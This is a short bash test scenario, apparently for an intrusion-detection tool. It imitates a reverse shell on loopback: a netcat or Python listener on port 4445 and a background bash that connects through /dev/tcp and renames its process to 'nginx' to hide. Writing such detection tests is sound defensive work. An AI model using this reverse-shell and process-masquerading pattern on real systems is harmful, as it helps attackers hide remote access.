#!/usr/bin/env bash
# Attack: the reverse shell of the reverse-shell scenario, but the shell shows
# the name of a web server instead of its own (both ends are on 127.0.0.1).
# Runs as root inside the VM. Expect: P5.
set -euo pipefail
cd /

if ! command -v nc >/dev/null 2>&1 && command -v apt-get >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq netcat-openbsd >/dev/null
fi

rm -f /tmp/.driftkey-nc2 && mkfifo -m 600 /tmp/.driftkey-nc2
if command -v nc >/dev/null 2>&1; then
  setsid nohup nc -lk 127.0.0.1 4445 <>/tmp/.driftkey-nc2 >/dev/null 2>&1 &
else # Red Hat's images have no nc; the shell at the other end is the attack
  setsid nohup python3 -c 'import socket
s = socket.socket(); s.setsockopt(1, 2, 1); s.bind(("127.0.0.1", 4445)); s.listen(); held = []
while True: held.append(s.accept())' </dev/null >/dev/null 2>&1 &
fi
sleep 1
setsid nohup bash -c 'exec 3<>/dev/tcp/127.0.0.1/4445; echo nginx > /proc/self/comm; while read -r _ <&0; do :; done <&3 >&3 2>&3; : driftkey-renamed' </dev/null >/dev/null 2>&1 &
sleep 1
